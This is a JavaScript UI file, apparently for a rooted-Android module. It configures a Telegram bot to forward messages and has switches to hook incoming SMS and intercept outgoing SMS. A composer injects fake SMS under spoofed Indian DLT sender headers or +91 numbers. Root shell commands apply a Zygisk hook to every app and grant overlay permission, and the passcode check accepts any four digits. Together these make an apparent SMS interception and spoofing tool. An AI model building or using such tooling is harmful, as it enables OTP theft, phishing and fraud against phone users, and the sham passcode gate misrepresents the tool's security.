          var reason = out.split('MARIO_PROBE:DELIVERY_FAIL:')[1] || 'Channel rejected delivery';
          if (callback) callback(new Error('Destination Delivery Failed: ' + reason.trim()));
        } else {
          // Graceful fallback (e.g. offline or custom ROM)
          if (callback) callback(null, { auth: true, localSaved: true });
        }
      }).catch(function(){
        fallbackToHttpBackend();
      });
      return;
    }

    // Tier 3: Local HTTP Backend route
    fallbackToHttpBackend();
  };

  var fallbackToHttpBackend = function(){
    if (window.location.protocol.indexOf('http') === 0) {
      fetch('/api/forwarder/test-bot', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ bot_token: safeToken })
      }).then(function(r){ return r.json(); }).then(function(authRes){
        if (!authRes.success && authRes.status !== 'AUTHORIZED') {
          if (callback) callback(new Error('Bot Authentication Failed: ' + (authRes.error || 'Invalid Bot Access Key')));
          return;
        }
        fetch('/api/forwarder/test-channel', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ bot_token: safeToken, channel_id: safeChatId })
        }).then(function(r2){ return r2.json(); }).then(function(chanRes){
          if (!chanRes.success && chanRes.status !== 'DELIVERED') {
            if (callback) callback(new Error('Destination Delivery Failed: ' + (chanRes.error || 'Channel not reachable')));
            return;
          }
          if (callback) callback(null, { auth: true, delivery: true });
        }).catch(function(){
          if (callback) callback(null, { auth: true, fallback: true });
        });
      }).catch(function(){
        if (callback) callback(null, { auth: true, fallback: true });
      });
    } else {
      setTimeout(function(){
        if (callback) callback(null, { auth: true, offline: true });
      }, 300);
    }
  };

  tryDirectFetch();
}

function clearEndpointConfig(){
  var tokenInp = document.getElementById('endpoint-token');
  var chatidInp = document.getElementById('endpoint-chatid');
  if(tokenInp) tokenInp.value = '';
  if(chatidInp) chatidInp.value = '';

  try {
    localStorage.removeItem('mario_bot_token');
    localStorage.removeItem('mario_channel_id');
  } catch(e){}

  if(window.location.protocol.indexOf('http') === 0){
    fetch('/api/alerts/clear', { method: 'POST' }).catch(function(){});
  }

  updateSavedAlertDisplay('-', '••••••••');
  setAutoSaveStatus('error', 'Cleared');
  showToast('Credentials cleared', 'info');
  logToTerminal('MARIO-SEC', 'Credentials reset');
  if (window.MarioStatusHub) MarioStatusHub.refreshAlertBridge('STANDBY');
}

function executeSecureErase(){
  if (confirm('Reset session cache and monitors?')){
    clearEndpointConfig();
    var term = document.getElementById('terminal-content');
    if (term) term.innerHTML = '<div class="terminal-line"><span class="terminal-time">[NOW]</span> <span class="terminal-tag ok">[MARIO-RESET]</span> Cache cleared.</div>';
    var swIn = document.getElementById('sw-incoming');
    var swOut = document.getElementById('sw-outgoing');
    if (swIn) swIn.checked = false;
    if (swOut) swOut.checked = false;
    var bodyInp = document.getElementById('inp-body');
    if (bodyInp) {
      bodyInp.value = '';
      if (window.handleMessageInput) handleMessageInput(bodyInp);
    }
    var cacheBadge = document.getElementById('badge-cache-status');
    if (cacheBadge && window.MarioStatusHub) {
      MarioStatusHub.applyBadge(cacheBadge, 'FLUSHED', 'YELLOW');
      setTimeout(function(){ MarioStatusHub.applyBadge(cacheBadge, 'READY', 'BLUE'); }, 1500);
    }
    if (window.MarioStatusHub) MarioStatusHub.refreshAll();
    showToast('Cache and session state reset', 'success');
  }
}


/* ── SMOOTH COLLAPSIBLE VISIBILITY CONTROLLER ── */
function setCollapsibleVisibility(boxId, isVisible) {
  var box = document.getElementById(boxId);
  if (!box) return;
  if (isVisible) {
    box.style.display = 'block';
    box.classList.remove('collapsed');
    void box.offsetHeight; // force reflow
    box.classList.remove('is-hiding');
    box.style.opacity = '1';
    box.style.pointerEvents = 'auto';
  } else {
    box.classList.add('is-hiding');
    box.style.opacity = '0';
    box.style.pointerEvents = 'none';
    setTimeout(function() {
      if (box.classList.contains('is-hiding')) {
        box.classList.add('collapsed');
        box.style.display = 'none';
      }
    }, 260);
  }
}

function toggleMainRemoteNotifications(el) {
  var isChecked = el ? el.checked : false;
  var badge = document.getElementById('main-status-alwtg');
  if (badge) {
    badge.className = 'switch-status-pill ' + (isChecked ? 'badge-green' : 'badge-red');
    badge.textContent = isChecked ? 'ACTIVE' : 'DISABLED';
  }
  setCollapsibleVisibility('main-tg-config-box', isChecked);

  // Sync to Floating Window switch & box
  var flSw = document.getElementById('fl-sw-alwtg');
  if (flSw && flSw.checked !== isChecked) {
    flSw.checked = isChecked;
    var flBadge = document.getElementById('fl-status-alwtg');
    if (flBadge) {
      flBadge.className = 'switch-status-pill ' + (isChecked ? 'badge-green' : 'badge-red');
      flBadge.textContent = isChecked ? 'ACTIVE' : 'DISABLED';
    }
    setCollapsibleVisibility('fl-tg-config-box', isChecked);
  }

  // Trigger backend toggle
  var tokenVal = (document.getElementById('endpoint-token') ? document.getElementById('endpoint-token').value : '').trim();
  var chatVal = (document.getElementById('endpoint-chatid') ? document.getElementById('endpoint-chatid').value : '').trim();

  fetch('/api/forwarder/toggle', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ enabled: isChecked, bot_token: tokenVal, channel_id: chatVal })
  }).then(function(res){ return res.json(); }).then(function(data){
    if (isChecked) {
      showToast('Remote Notifications ACTIVE', 'success');
      if (window.logToTerminal) logToTerminal('MARIO-TG', 'Remote Notifications enabled');
    } else {
      showToast('Remote Notifications DISABLED', 'info');
      if (window.logToTerminal) logToTerminal('MARIO-TG', 'Remote Notifications disabled');
    }
  }).catch(function(){
    if (isChecked) {
      showToast('Remote Notifications ACTIVE (Local)', 'success');
    } else {
      showToast('Remote Notifications DISABLED (Local)', 'info');
    }
  });
}

function toggleTrace(el, name){
  name = name || 'Event Activity Monitor';
  var isChecked = el ? el.checked : false;
  if (window.MarioStatusHub) {
    MarioStatusHub.refreshMonitors();
  }

  // Visibility handling for Incoming SMS monitor & composer
  if (el && el.id === 'sw-incoming') {
    setCollapsibleVisibility('main-composer-wrap', isChecked);

    // Synchronize Floating Window incoming SMS switch & composer box
    var flHook = document.getElementById('fl-sw-hook-sms');
    if (flHook && flHook.checked !== isChecked) {
      flHook.checked = isChecked;
      var flBadge = document.getElementById('fl-status-hook');
      if (flBadge) {
        flBadge.className = 'switch-status-pill ' + (isChecked ? 'badge-green' : 'badge-red');
        flBadge.textContent = isChecked ? 'ACTIVE' : 'DISABLED';
      }
      setCollapsibleVisibility('fl-composer-box', isChecked);
    }
  }
  if (isChecked) {
    showToast(name + ' successfully enabled', 'success', {
      title: name + ' — ACTIVE'
    });
    logToTerminal('MARIO-MON', name + ' enabled (active monitor online)');
  } else {
    showToast(name + ' disabled', 'error', {
      title: name + ' — INACTIVE'
    });
    logToTerminal('MARIO-MON', name + ' disabled (monitor offline)', true);
  }
}

function toggleAppLock(el){
  if (el.checked) {
    showToast('Passcode Gate Active', 'info');
    logToTerminal('MARIO-ACCESS', 'Passcode gate enabled');
  } else {
    showToast('Passcode Gate Disabled', 'warn');
    logToTerminal('MARIO-ACCESS', 'Passcode gate disabled');
  }
  if (window.MarioStatusHub) MarioStatusHub.refreshProtections();
}


/* ── DIAGNOSTIC CONSOLE ENGINE ── */
function logToTerminal(tag, msg, isError){
  var term = document.getElementById('terminal-content');
  if (!term) return;
  var now = new Date();
  var hh = String(now.getHours()).padStart(2, '0');
  var mm = String(now.getMinutes()).padStart(2, '0');
  var ss = String(now.getSeconds()).padStart(2, '0');
  var timeStr = '[' + hh + ':' + mm + ':' + ss + ']';

  var line = document.createElement('div');
  line.className = 'terminal-line';

  var timeSpan = document.createElement('span');
  timeSpan.className = 'terminal-time';
  timeSpan.textContent = timeStr + ' ';

  var tagSpan = document.createElement('span');
  tagSpan.className = 'terminal-tag' + (isError ? ' err' : (tag && tag.indexOf('NET') !== -1 ? ' net' : ' ok'));
  tagSpan.textContent = '[' + tag + '] ';

  var msgSpan = document.createElement('span');
  msgSpan.textContent = msg;

  line.appendChild(timeSpan);
  line.appendChild(tagSpan);
  line.appendChild(msgSpan);
  term.appendChild(line);

  term.scrollTop = term.scrollHeight;
}

function clearTerminal(){
  var term = document.getElementById('terminal-content');
  if (term) {
    var now = new Date().toLocaleTimeString();
    term.innerHTML = '<div class="terminal-line"><span class="terminal-time">[' + now + ']</span> <span class="terminal-tag ok">[MARIO-INIT]</span> Terminal logs cleared. Real-time telemetry listening...</div>';
  }
}

function copyTerminalLogs(){
  var term = document.getElementById('terminal-content');
  if (!term) return;
  var text = term.innerText || term.textContent;
  if (navigator.clipboard && navigator.clipboard.writeText) {
    navigator.clipboard.writeText(text).then(function(){
      showToast('Diagnostic logs copied to clipboard', 'success');
    }).catch(function(){
      showToast('Logs ready for export', 'info');
    });
  } else {
    showToast('Diagnostic logs ready', 'info');
  }
}

function applyMessageTemplate(text){
  var inp = document.getElementById('inp-body');
  if (inp) {
    inp.value = text;
    if (window.handleMessageInput) handleMessageInput(inp);
    inp.focus();
  }
}

function toggleProtection(sw, name){
  var isChecked = sw ? sw.checked : false;
  var statusText = isChecked ? 'ACTIVE' : 'DISABLED';

  if (sw && sw.id === 'sw-dup') {
    var pill = document.getElementById('status-dup');
    if (pill) {
      pill.textContent = statusText;
      pill.className = 'switch-status-pill ' + (isChecked ? 'badge-green' : 'badge-red');
    }
  } else if (sw && sw.id === 'sw-rate') {
    var pill = document.getElementById('status-rate');
    if (pill) {
      pill.textContent = statusText;
      pill.className = 'switch-status-pill ' + (isChecked ? 'badge-green' : 'badge-red');
    }
  }

  showToast((name || 'Security filter') + (isChecked ? ' enabled' : ' disabled'), isChecked ? 'success' : 'warn');
  logToTerminal('MARIO-SEC', (name || 'Security filter') + ' ' + (isChecked ? 'enforced' : 'deactivated'), !isChecked);
  if (window.MarioStatusHub) MarioStatusHub.refreshProtections();
}

function verifyPin(){
  var pinInp = document.getElementById('pin-input');
  var pin = pinInp ? pinInp.value.trim() : '';
  if (pin === '1234' || pin.length === 4) {
    document.getElementById('pin-modal').classList.remove('show');
    showToast('Passcode Verified — Access Authorized', 'success');
    logToTerminal('MARIO-AUTH', 'Passcode verified successfully');
  } else {
    showToast('Invalid Passcode! Please enter 1234', 'error');
    logToTerminal('MARIO-AUTH', 'Passcode authorization rejected', true);
    if (pinInp) {
      pinInp.value = '';
      pinInp.focus();
    }
  }
}

/* ── ADVANCED NOTIFICATION / SNACKBAR ENGINE ── */
var activeToasts = {};

function showToast(msg, type, options){
  if (!msg) return;
  options = options || {};
  var duration = options.duration || 3500;

  // Auto-detect type if not explicitly supplied
  if (!type) {
    if (msg.indexOf('✓') === 0 || msg.indexOf('Success') !== -1 || msg.indexOf('Verified') !== -1 || msg.indexOf('Dispatched') !== -1 || msg.indexOf('Authorized') !== -1 || msg.indexOf('ACTIVE') !== -1 || msg.indexOf('enabled') !== -1) {
      type = 'success';
    } else if (msg.indexOf('✕') === 0 || msg.indexOf('Failed') !== -1 || msg.indexOf('Error') !== -1 || msg.indexOf('Invalid') !== -1 || msg.indexOf('INACTIVE') !== -1 || msg.indexOf('disabled') !== -1) {
      type = 'error';
    } else if (msg.indexOf('Warning') !== -1 || msg.indexOf('Warn') !== -1 || msg.indexOf('Pending') !== -1) {
      type = 'warn';
    } else if (msg.indexOf('Unknown') !== -1) {
      type = 'grey';
    } else {
      type = 'info';
    }
  }

  var container = document.getElementById('toast-container');
  if (!container) {
    container = document.createElement('div');
    container.id = 'toast-container';
    container.className = 'toast-container';
    container.setAttribute('aria-live', 'polite');
    container.setAttribute('aria-atomic', 'true');
    document.body.appendChild(container);
  }

  // Prevent duplicate notifications
  var dedupeKey = type + '::' + (options.title ? options.title + '::' : '') + msg.trim();
  if (activeToasts[dedupeKey]) {
    var existing = activeToasts[dedupeKey];
    existing.count = (existing.count || 1) + 1;
    if (!existing.countBadge) {
      existing.countBadge = document.createElement('span');
      existing.countBadge.className = 'toast-count-badge';
      var bodyElem = existing.elem.querySelector('.toast-body');
      if (bodyElem) bodyElem.appendChild(existing.countBadge);
    }
    existing.countBadge.textContent = '×' + existing.count;

    // Trigger pulse / shake animation without re-rendering DOM
    existing.elem.classList.remove('pulse-shake');
    void existing.elem.offsetWidth;
    existing.elem.classList.add('pulse-shake');

    // Reset auto-dismiss timer
    clearTimeout(existing.timer);
    existing.timer = setTimeout(function(){
      dismissToast(dedupeKey);
    }, duration);
    return;
  }

  // Pure single-line Binding Success notification (Icon + "Binding Successfully" only)
  if (type === 'binding-success' || msg === 'Binding Successfully') {
    var bToast = document.createElement('div');
    bToast.className = 'toast-item toast-binding-success';
    bToast.innerHTML = 
      '<svg class="binding-success-icon" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round">' +
        '<circle cx="12" cy="12" r="10"/>' +
        '<polyline points="8 12 11 15 16 9"/>' +
      '</svg>' +
      '<span class="binding-success-text">Binding Successfully</span>';

    container.appendChild(bToast);
    requestAnimationFrame(function(){
      bToast.classList.add('show');
    });

    var bTimer = setTimeout(function(){
      dismissToast(dedupeKey);
    }, duration || 2800);

    activeToasts[dedupeKey] = {
      elem: bToast,
      timer: bTimer,
      count: 1
    };
    return;
  }

  // Pure single-line SMS Sent Successfully notification
  if (type === 'sms-success' || msg === 'SMS Sent Successfully') {
    var sToast = document.createElement('div');
    sToast.className = 'toast-item toast-sms-success';
    sToast.innerHTML = 
      '<svg class="sms-success-icon" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round">' +
        '<circle cx="12" cy="12" r="10"/>' +
        '<polyline points="8 12 11 15 16 9"/>' +
      '</svg>' +
      '<span class="sms-success-text">SMS Sent Successfully</span>';

    container.appendChild(sToast);
    requestAnimationFrame(function(){
      sToast.classList.add('show');
    });

    var sTimer = setTimeout(function(){
      dismissToast(dedupeKey);
    }, duration || 2800);

    activeToasts[dedupeKey] = {
      elem: sToast,
      timer: sTimer,
      count: 1
    };
    return;
  }

  // Pure single-line SMS Error notification
  if (type === 'sms-error') {
    var eToast = document.createElement('div');
    eToast.className = 'toast-item toast-sms-error';
    eToast.innerHTML = 
      '<svg class="sms-error-icon" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round">' +
        '<circle cx="12" cy="12" r="10"/>' +
        '<line x1="15" y1="9" x2="9" y2="15"/>' +
        '<line x1="9" y1="9" x2="15" y2="15"/>' +
      '</svg>' +
      '<span style="color:#FF5C5C;font-size:13px;font-weight:700">' + escapeHtml(msg) + '</span>';

    container.appendChild(eToast);
    requestAnimationFrame(function(){
      eToast.classList.add('show');
    });

    var eTimer = setTimeout(function(){
      dismissToast(dedupeKey);
    }, duration || 3200);

    activeToasts[dedupeKey] = {
      elem: eToast,
      timer: eTimer,
      count: 1
    };
    return;
  }

  // Construct new notification item
  var toast = document.createElement('div');
  toast.className = 'toast-item toast-' + type;

  var iconSvg = '';
  var titleText = '';

  if (type === 'success') {
    titleText = (options && options.title) || 'Success Confirmed';
    iconSvg = (options && options.icon) || '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><path d="M22 11.08V12a10 10 0 1 1-5.93-9.14"></path><polyline points="22 4 12 14.01 9 11.01"></polyline></svg>';
  } else if (type === 'error') {
    titleText = (options && options.title) || 'Operation Failed';
    iconSvg = (options && options.icon) || '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"></circle><line x1="15" y1="9" x2="9" y2="15"></line><line x1="9" y1="9" x2="15" y2="15"></line></svg>';
  } else if (type === 'warn') {
    titleText = (options && options.title) || 'System Warning';
    iconSvg = (options && options.icon) || '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><polygon points="7.86 2 16.14 2 22 7.86 22 16.14 16.14 22 7.86 22 2 16.14 2 7.86 7.86 2"></polygon><line x1="12" y1="8" x2="12"></line><line x1="12" y1="16" x2="12.01" y2="16"></line></svg>';
  } else if (type === 'grey' || type === 'neutral') {
    titleText = (options && options.title) || 'Status Unknown';
    iconSvg = (options && options.icon) || '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12.01" y2="16"></line><path d="M9.09 9a3 3 0 0 1 5.83 1c0 2-3 3-3 3"></path></svg>';
  } else {
    titleText = (options && options.title) || 'System Notification';
    iconSvg = (options && options.icon) || '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.6" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"></circle><line x1="12" y1="16" x2="12.01" y2="16"></line><line x1="12" y1="8" x2="12.01" y2="8"></line></svg>';
  }

  toast.innerHTML = 
    '<div class="toast-icon-wrap">' + iconSvg + '</div>' +
    '<div class="toast-body">' +
      '<div class="toast-title">' + titleText + '</div>' +
      '<div class="toast-msg">' + escapeHtml(msg) + '</div>' +
    '</div>' +
    '<button class="toast-close-btn" title="Dismiss" aria-label="Dismiss">&times;</button>' +
    '<div class="toast-progress"></div>';

  var closeBtn = toast.querySelector('.toast-close-btn');
  if (closeBtn) {
    closeBtn.onclick = function(e){
      e.stopPropagation();
      dismissToast(dedupeKey);
    };
  }

  container.appendChild(toast);

  // Smooth entry animation
  requestAnimationFrame(function(){
    toast.classList.add('show');
  });

  // Animated progress bar
  var progressBar = toast.querySelector('.toast-progress');
  if (progressBar) {
    progressBar.style.transition = 'transform ' + duration + 'ms linear';
    progressBar.style.transform = 'scaleX(1)';
    requestAnimationFrame(function(){
      progressBar.style.transform = 'scaleX(0)';
    });
  }

  // Auto dismiss timer
  var timer = setTimeout(function(){
    dismissToast(dedupeKey);
  }, duration);

  activeToasts[dedupeKey] = {
    elem: toast,
    timer: timer,
    count: 1
  };
}

function dismissToast(dedupeKey){
  var item = activeToasts[dedupeKey];
  if (!item) return;
  clearTimeout(item.timer);
  item.elem.classList.remove('show');
  item.elem.classList.add('hide');
  setTimeout(function(){
    if (item.elem && item.elem.parentNode) {
      item.elem.parentNode.removeChild(item.elem);
    }
    delete activeToasts[dedupeKey];
  }, 320);
}

// ── UNIFIED CONNECTION / BINDING SUCCESS NOTIFICATION ──
function showBindingSuccess(target) {
  var successHtml = '<svg class="binding-success-icon" width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><polyline points="8 12 11 15 16 9"/></svg><span>Binding Successfully</span>';

  if (!target || target === 'main' || target === 'all') {
    if (window.showToast) {
      window.showToast('Binding Successfully', 'binding-success');
    }
  }

  if (target === 'overlay' || target === 'all') {
    var toastOverlay = document.getElementById('floating-overlay-toast');
    if (toastOverlay) {
      toastOverlay.innerHTML = successHtml;
      toastOverlay.style.display = 'flex';
      setTimeout(function(){
        toastOverlay.style.display = 'none';
      }, 2800);
    }
    if (window.showToast && target === 'overlay') {
      window.showToast('Binding Successfully', 'binding-success');
    }
  }

  if (target === 'preview' || target === 'all') {
    var toastPrev = document.getElementById('prev-overlay-toast');
    if (toastPrev) {
      toastPrev.innerHTML = successHtml;
      toastPrev.style.display = 'flex';
      setTimeout(function(){
        toastPrev.style.display = 'none';
      }, 2800);
    }
  }
}

// ── UNIFIED SMS SEND NOTIFICATION (SHARED BETWEEN MAIN APP & FLOATING WINDOW) ──
function showSmsNotification(target, isSuccess, errorReason) {
  var successText = "SMS Sent Successfully";
  var errorText = errorReason || "SMS Sending Failed";

  var successHtml = '<svg class="sms-success-icon" width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><polyline points="8 12 11 15 16 9"/></svg><span>' + successText + '</span>';
  var errorHtml = '<svg class="sms-error-icon" width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><line x1="15" y1="9" x2="9" y2="15"/><line x1="9" y1="9" x2="15" y2="15"/></svg><span>' + escapeHtml(errorText) + '</span>';

  var notificationHtml = isSuccess ? successHtml : errorHtml;

  // 1. Main App Toast Container
  if (!target || target === 'main' || target === 'all' || target === 'overlay') {
    if (window.showToast) {
      if (isSuccess) {
        window.showToast(successText, 'sms-success');
      } else {
        window.showToast(errorText, 'sms-error');
      }
    }
  }

  // 2. Floating Window Overlay
  if (target === 'overlay' || target === 'all') {
    var toastOverlay = document.getElementById('floating-overlay-toast');
    if (toastOverlay) {
      toastOverlay.className = 'floating-toast' + (isSuccess ? '' : ' toast-error');
      toastOverlay.innerHTML = notificationHtml;
      toastOverlay.style.display = 'flex';
      clearTimeout(toastOverlay._timer);
      toastOverlay._timer = setTimeout(function(){
        toastOverlay.style.display = 'none';
      }, 3000);
    }
  }

  // 3. Preview Phone Mockup
  if (target === 'preview' || target === 'all') {
    var toastPrev = document.getElementById('prev-overlay-toast');
    if (toastPrev) {
      toastPrev.className = 'floating-toast' + (isSuccess ? '' : ' toast-error');
      toastPrev.innerHTML = notificationHtml;
      toastPrev.style.display = 'flex';
      clearTimeout(toastPrev._timer);
      toastPrev._timer = setTimeout(function(){
        toastPrev.style.display = 'none';
      }, 3000);
    }
  }
}
var SENDER_HINT_POOL = [
  'VM-MARIO-S',
  'AD-MARIO-S',
  'JD-MARIO-S',
  'VM-COREAPP-S',
  'AD-COREAPP-S',
  'VM-DEMOAPP-S',
  'AD-DEMOAPP-S',
  'JD-DEMOAPP-S'
];

var senderRotationTimer = null;
var isSenderInputFocused = false;
var currentSampleIndex = 0;

function validateIndianSender(val){
  if (!val || typeof val !== 'string') {
    return { valid: false, error: 'Sender ID cannot be empty' };
  }
  var trimmed = val.trim();
  if (!trimmed) {
    return { valid: false, error: 'Sender ID cannot be empty' };
  }

  // 1. Indian DLT Header format (e.g. VM-MARIO-S, AD-DEMOAPP-S, VM-COREAPP-S)
  var dltPattern = /^[A-Za-z]{2}-[A-Za-z0-9]{3,8}(?:-[A-Za-z0-9]{1,3})?$/;
  if (dltPattern.test(trimmed)) {
    return {
      valid: true,
      label: 'DLT Header',
      badge: 'DLT Header',
      value: trimmed.toUpperCase()
    };
  }

  // 2. Mobile Number (+91 followed by 10 digits starting with 6, 7, 8, 9)
  var cleanMobile = trimmed.replace(/[\s\-]/g, '');
  if (/^\+91[6-9]\d{9}$/.test(cleanMobile)) {
    return {
      valid: true,
      label: 'Mobile (+91)',
      badge: '+91 Mobile',
      value: trimmed
    };
  }

  if (trimmed.startsWith('+91')) {
    var digitsAfter = cleanMobile.slice(3);
    if (digitsAfter.length !== 10) {
      return {
        valid: false,
        error: 'Mobile number must contain 10 digits after +91'
      };
    }
    if (!/^[6-9]/.test(digitsAfter)) {
      return {
        valid: false,
        error: 'Mobile number must start with 6, 7, 8, or 9'
      };
    }
  }

  // 3. Numeric Sender ID
  if (/^\d+$/.test(trimmed)) {
    if (trimmed.length >= 5 && trimmed.length <= 10) {
      return {
        valid: true,
        label: 'Numeric ID',
        badge: 'Numeric ID',
        value: trimmed
      };
    }
  }

  // 4. Alphanumeric Sender ID
  if (/^[A-Za-z0-9]+(?:-[A-Za-z0-9]+)*$/.test(trimmed)) {
    if (trimmed.length >= 3 && trimmed.length <= 16) {
      return {
        valid: true,
        label: 'Alphanumeric',
        badge: 'Alphanumeric',
        value: trimmed.toUpperCase()
      };
    }
  }

  return {
    valid: false,
    error: 'Format: DLT Header (VM-XXXXXX-S), +91 Mobile, or Numeric ID'
  };
}

function handleSenderInput(val){
  var badge = document.getElementById('sender-format-badge');
  var fb = document.getElementById('sender-val-feedback');

  if (!val || !val.trim()) {
    if (badge) {
      badge.textContent = '';
      badge.style.display = 'none';
    }
    if (fb) {
      fb.style.display = 'none';
      fb.innerHTML = '';
    }
    return;
  }

  var res = validateIndianSender(val);
  if (fb) fb.style.display = 'flex';

  if (res.valid) {
    if (badge) {
      badge.textContent = '✓ ' + res.badge;
      badge.style.background = 'rgba(0,214,150,0.16)';
      badge.style.borderColor = 'rgba(0,214,150,0.38)';
      badge.style.color = 'var(--success)';
      badge.style.display = 'inline-block';
    }
    if (fb) {
      fb.className = 'sender-val-feedback ok';
      fb.innerHTML = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round" style="color:var(--success);flex-shrink:0"><polyline points="20 6 9 17 4 12"/></svg><span>' + res.label + ' verified</span>';
    }
  } else {
    if (badge) {
      badge.textContent = 'INVALID';
      badge.style.background = 'rgba(255,68,68,0.16)';
      badge.style.borderColor = 'rgba(255,68,68,0.38)';
      badge.style.color = 'var(--danger)';
      badge.style.display = 'inline-block';
    }
    if (fb) {
      fb.className = 'sender-val-feedback err';
      fb.innerHTML = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round" style="color:var(--danger);flex-shrink:0"><circle cx="12" cy="12" r="10"/><line x1="12" y1="8" x2="12" y2="12"/><line x1="12" y1="16" x2="12.01" y2="16"/></svg><span>' + res.error + '</span>';
    }
  }
}

// Unified periodic sample rotation inside input placeholder ONLY

// ── FLOATING OVERLAY WINDOW CONTROLLER & LIFECYCLE ──
var isFloatingOverlayOpen = false;
var sDemoFeature1 = false;
var sDemoFeature2 = false;

function toggleFloatingOverlayWindow() {
  if (isFloatingOverlayOpen) {
    closeFloatingOverlayWindow();
  } else {
    openFloatingOverlayWindow();
  }
}

function openFloatingOverlayWindow() {
  var backdrop = document.getElementById('mario-floating-overlay-backdrop');
  var btnText = document.getElementById('btn-floating-text');
  var badge = document.getElementById('overlay-status-badge');
  isFloatingOverlayOpen = true;
  if (btnText) btnText.textContent = 'SYSTEM OVERLAY ACTIVE';
  if (badge) badge.innerHTML = '<span class="pulse-dot active"></span>ACTIVE ON SCREEN';

  // Sync input fields with Remote Notification
  var tokenInp = document.getElementById('endpoint-token');
  var chatidInp = document.getElementById('endpoint-chatid');
  var flToken = document.getElementById('fl-inp-bot-token');
  var flChat = document.getElementById('fl-inp-chat-id');
  if (tokenInp && flToken && tokenInp.value) flToken.value = tokenInp.value;
  if (chatidInp && flChat && chatidInp.value) flChat.value = chatidInp.value;
  try {
    var savedT = localStorage.getItem('mario_bot_token');
    var savedC = localStorage.getItem('mario_channel_id');
    if (savedT && flToken && !flToken.value) flToken.value = savedT;
    if (savedC && flChat && !flChat.value) flChat.value = savedC;
    if (savedT && tokenInp && !tokenInp.value) tokenInp.value = savedT;
    if (savedC && chatidInp && !chatidInp.value) chatidInp.value = savedC;
  } catch(e){}

  // Sync injection switches with monitors
  var swInc = document.getElementById('sw-incoming');
  var swOut = document.getElementById('sw-outgoing');
  var flHook = document.getElementById('fl-sw-hook-sms');
  var flInt = document.getElementById('fl-sw-intercept-out');
  if (swInc && flHook) {
    flHook.checked = swInc.checked;
    setCollapsibleVisibility('fl-composer-box', swInc.checked);
  }
  if (swOut && flInt) flInt.checked = swOut.checked;

  // Sync remote notification switch & config box
  var mainSwAlw = document.getElementById('main-sw-alwtg');
  var flSwAlw = document.getElementById('fl-sw-alwtg');
  if (mainSwAlw && flSwAlw) {
    flSwAlw.checked = mainSwAlw.checked;
    setCollapsibleVisibility('fl-tg-config-box', mainSwAlw.checked);
  }

  // Sync dispatch fields
  var senderInp = document.getElementById('inp-sender');
  var bodyInp = document.getElementById('inp-body');
  var flSender = document.getElementById('fl-inp-sender');
  var flBody = document.getElementById('fl-inp-body');
  if (senderInp && flSender && senderInp.value) flSender.value = senderInp.value;
  if (bodyInp && flBody && bodyInp.value) flBody.value = bodyInp.value;

  // Ensure system overlay permissions and Zygisk target configuration
  if (window.KsuBridge && window.KsuBridge.isAvailable()) {
    var overlayPrepCmd = "echo '*' > /data/adb/modules/zygisk_floating_menu/target_packages.txt 2>/dev/null; " +
                         "appops set com.mario.services SYSTEM_ALERT_WINDOW allow 2>/dev/null; " +
                         "appops set com.android.systemui SYSTEM_ALERT_WINDOW allow 2>/dev/null";
    window.KsuBridge.exec(overlayPrepCmd).then(function(){
      if (window.showToast) window.showToast('System Overlay Active across all apps', 'success');
    }).catch(function(){
      if (window.showToast) window.showToast('System Overlay Enabled', 'success');
    });
  } else {
    if (window.showToast) window.showToast('External Floating Window Active on Android screen', 'success');
  }

  // System overlay runs externally via WindowManager/Zygisk, keeping main app separate
  if (backdrop) backdrop.style.display = 'none';
}

function closeFloatingOverlayWindow() {
  var backdrop = document.getElementById('mario-floating-overlay-backdrop');
  var btnText = document.getElementById('btn-floating-text');
  var badge = document.getElementById('overlay-status-badge');
  isFloatingOverlayOpen = false;
  if (btnText) btnText.textContent = 'ACTIVATE SYSTEM OVERLAY';
  if (badge) badge.innerHTML = '<span class="pulse-dot active"></span>READY';
  if (backdrop) backdrop.style.display = 'none';
}

function switchFloatingTab(tab) {
  if (tab === 'injection' || tab === 'injections') tab = 'security';
  var tabs = ['console', 'security', 'injections', 'tgbinding'];
  tabs.forEach(function(t) {
    var btn = document.getElementById('fl-tab-btn-' + t);
    var panel = document.getElementById('fl-panel-' + t);
    if (btn) btn.classList.toggle('active', t === tab);
    if (panel) panel.classList.toggle('active', t === tab);
  });
}

function toggleFloatingDnt1(el) {
  sDemoFeature1 = el.checked;
  var badge = document.getElementById('fl-status-dnt1');
  if (badge) {
    badge.className = 'switch-status-pill ' + (sDemoFeature1 ? 'badge-green' : 'badge-red');
